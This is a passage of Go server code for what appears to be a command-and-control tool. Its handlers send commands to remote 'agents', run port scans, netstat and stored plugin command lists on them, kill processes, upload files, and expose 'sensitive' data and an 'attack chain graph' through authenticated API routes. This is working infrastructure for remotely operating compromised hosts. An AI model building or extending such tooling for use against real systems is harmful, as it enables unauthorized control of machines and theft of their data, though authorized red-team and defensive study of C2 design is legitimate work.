	out, err := s.c2ExecAndWait(r, b.AgentID, cmd)
	if err != nil {
		out = "[failed] " + err.Error()
	}
	s.c2Audit(b.AgentID, "", "portscan", b.Host)
	s.c2GraphAction(b.AgentID, "action", "Port scan "+b.Host+" ("+fmt.Sprint(len(b.Ports))+" ports)", truncateStr(out, 1200), err == nil)
	writeJSON(w, 200, map[string]any{"output": out})
}

// c2xNetNetstat netstat.
func (s *Server) c2xNetNetstat(w http.ResponseWriter, r *http.Request) {
	var b struct {
		AgentID string `json:"agent_id"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil || b.AgentID == "" {
		writeErr(w, 400, "agent_id is required")
		return
	}
	var cmd string
	if s.c2IsWin(r.Context(), b.AgentID) {
		cmd = "netstat -ano"
	} else {
		cmd = "netstat -antp 2>/dev/null | head -80 || netstat -an | head -80"
	}
	out, err := s.c2ExecAndWait(r, b.AgentID, cmd)
	if err != nil {
		out = "[failed] " + err.Error()
	}
	writeJSON(w, 200, map[string]any{"output": out})
}

// c2xPluginsList plugin list.
func (s *Server) c2xPluginsList(w http.ResponseWriter, r *http.Request) {
	rows, err := s.m.PG().Query(`SELECT id, name, COALESCE(description,''), builtin FROM c2_plugins ORDER BY builtin DESC, id`)
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	defer rows.Close()
	type plugin struct {
		ID          int64  `json:"id"`
		Name        string `json:"name"`
		Description string `json:"description"`
		Builtin     bool   `json:"builtin"`
	}
	out := []plugin{}
	for rows.Next() {
		var it plugin
		if err := rows.Scan(&it.ID, &it.Name, &it.Description, &it.Builtin); err != nil {
			continue
		}
		out = append(out, it)
	}
	writeJSON(w, 200, map[string]any{"plugins": out})
}

// c2xPluginsRun runs a plugin (OS-aware command set, aggregating step by step).
func (s *Server) c2xPluginsRun(w http.ResponseWriter, r *http.Request) {
	var b struct {
		AgentID  string `json:"agent_id"`
		PluginID int64  `json:"plugin_id"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil || b.AgentID == "" || b.PluginID <= 0 {
		writeErr(w, 400, "agent_id/plugin_id are required")
		return
	}
	var name string
	var cmdsB, wcmdsB []byte
	if err := s.m.PG().QueryRow(`SELECT name, commands, COALESCE(commands_win,'') FROM c2_plugins WHERE id=$1`, b.PluginID).
		Scan(&name, &cmdsB, &wcmdsB); err != nil {
		writeErr(w, 404, "plugin not found")
		return
	}
	isWin := s.c2IsWin(r.Context(), b.AgentID)
	var commands []string
	if isWin && len(wcmdsB) > 4 {
		_ = json.Unmarshal(wcmdsB, &commands)
	}
	if len(commands) == 0 {
		if err := json.Unmarshal(cmdsB, &commands); err != nil || len(commands) == 0 {
			writeErr(w, 500, "failed to parse plugin commands")
			return
		}
	}
	cli := c2Client()
	type step struct {
		Cmd    string `json:"cmd"`
		Output string `json:"output"`
		Error  string `json:"error,omitempty"`
		MS     int64  `json:"ms"`
	}
	steps := []step{}
	for _, cmd := range commands {
		st := step{Cmd: cmd}
		start := time.Now()
		out, err := c2RunTaskWait(r.Context(), cli, b.AgentID, "exec", map[string]any{"cmd": cmd}, 25*time.Second)
		st.MS = time.Since(start).Milliseconds()
		if err != nil {
			st.Error = err.Error()
		} else {
			st.Output = truncateStr(out, 60000)
		}
		steps = append(steps, st)
	}
	okCnt := 0
	first := ""
	for _, st := range steps {
		if st.Error == "" {
			okCnt++
			if first == "" {
				first = st.Output
			}
		}
	}
	s.c2Audit(b.AgentID, "", "plugin_run", name)
	s.c2GraphAction(b.AgentID, "plugin", "Plugin "+name+fmt.Sprintf(" (%d/%d steps succeeded)", okCnt, len(steps)), truncateStr(first, 1200), okCnt > 0)
	writeJSON(w, 200, map[string]any{"plugin": name, "steps": steps})
}

// c2xGraph attack chain graph nodes.
func (s *Server) c2xGraph(w http.ResponseWriter, r *http.Request) {
	id := r.URL.Query().Get("agent_id")
	if id == "" {
		writeErr(w, 400, "agent_id is required")
		return
	}
	rows, err := s.m.PG().Query(`SELECT node_type, label, COALESCE(detail,''), status, created_at
		FROM c2_graph_nodes WHERE session_id=$1 ORDER BY id DESC LIMIT 100`, id)
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	defer rows.Close()
	type node struct {
		Type   string `json:"type"`
		Label  string `json:"label"`
		Detail string `json:"detail"`
		Status string `json:"status"`
		At     string `json:"at"`
	}
	out := []node{}
	for rows.Next() {
		var n node
		var ts time.Time
		if err := rows.Scan(&n.Type, &n.Label, &n.Detail, &n.Status, &ts); err != nil {
			continue
		}
		n.At = ts.Format("01-02 15:04:05")
		out = append(out, n)
	}
	writeJSON(w, 200, map[string]any{"nodes": out})
}

// c2xJSON tolerant marshal (never panics).
func c2xJSON(v any) json.RawMessage {
	b, _ := json.Marshal(v)
	return b
}

// ───────────────────────── route registration ─────────────────────────

func (s *Server) registerC2ClassicRoutes(mux *apiMux) {
	s.handle(mux, "GET /api/tools/c2/classic/page", perm.Authenticated, s.c2classicPage)
	s.handle(mux, "GET /api/tools/c2/classic/static/{p...}", perm.Authenticated, s.c2classicStatic)
	s.handle(mux, "GET /api/tools/c2/classic/stream", perm.Authenticated, s.c2classicStream)

	s.handle(mux, "GET /api/tools/c2/classic/agents", perm.Authenticated, s.c2xAgents)
	s.handle(mux, "POST /api/tools/c2/classic/agents/refresh", perm.Authenticated, s.c2xAgents)
	s.handle(mux, "GET /api/tools/c2/classic/agents/{id}/note", perm.Authenticated, s.c2xAgentNote)
	s.handle(mux, "POST /api/tools/c2/classic/agents/{id}/note", perm.Authenticated, s.c2xAgentNote)
	s.handle(mux, "POST /api/tools/c2/classic/command", perm.Authenticated, s.c2xCommand)
	s.handle(mux, "GET /api/tools/c2/classic/messages/{id}", perm.Authenticated, s.c2xMessages)
	s.handle(mux, "POST /api/tools/c2/classic/history/clear", perm.Authenticated, s.c2xHistoryClear)
	s.handle(mux, "GET /api/tools/c2/classic/files/{id}", perm.Authenticated, s.c2xFilesGet)
	s.handle(mux, "POST /api/tools/c2/classic/files/upload", perm.Authenticated, s.c2xFilesUpload)
	s.handle(mux, "POST /api/tools/c2/classic/files/sendit", perm.Authenticated, s.c2xStubOK)
	s.handle(mux, "GET /api/tools/c2/classic/sysinfo/{id}", perm.Authenticated, s.c2xSysinfo)
	s.handle(mux, "GET /api/tools/c2/classic/sysinfo/{id}/{sid}", perm.Authenticated, s.c2xSysinfo)
	s.handle(mux, "GET /api/tools/c2/classic/sensitive/{id}", perm.Authenticated, s.c2xSensitive)
	s.handle(mux, "GET /api/tools/c2/classic/sensitive/{id}/{sid}", perm.Authenticated, s.c2xSensitive)
	s.handle(mux, "GET /api/tools/c2/classic/stats", perm.Authenticated, s.c2xStats)
	s.handle(mux, "GET /api/tools/c2/classic/audit", perm.Authenticated, s.c2xAudit)
	s.handle(mux, "GET /api/tools/c2/classic/version", perm.Authenticated, s.c2xVersion)
	s.handle(mux, "GET /api/tools/c2/classic/settings", perm.Authenticated, s.c2xSettings)
	s.handle(mux, "POST /api/tools/c2/classic/settings", perm.Authenticated, s.c2xSettings)
	s.handle(mux, "POST /api/tools/c2/classic/issues/cleanup", perm.Authenticated, s.c2xStubOK)
	s.handle(mux, "GET /api/tools/c2/classic/backup", perm.Authenticated, s.c2xStubOK)
	s.handle(mux, "GET /api/tools/c2/classic/proc", perm.Authenticated, s.c2xProcList)
	s.handle(mux, "POST /api/tools/c2/classic/proc/kill", perm.Authenticated, s.c2xProcKill)
	s.handle(mux, "POST /api/tools/c2/classic/net/scan", perm.Authenticated, s.c2xNetScan)
	s.handle(mux, "POST /api/tools/c2/classic/net/netstat", perm.Authenticated, s.c2xNetNetstat)
	s.handle(mux, "GET /api/tools/c2/classic/plugins", perm.Authenticated, s.c2xPluginsList)
	s.handle(mux, "POST /api/tools/c2/classic/plugins/run", perm.Authenticated, s.c2xPluginsRun)
	s.handle(mux, "GET /api/tools/c2/classic/graph", perm.Authenticated, s.c2xGraph)
}
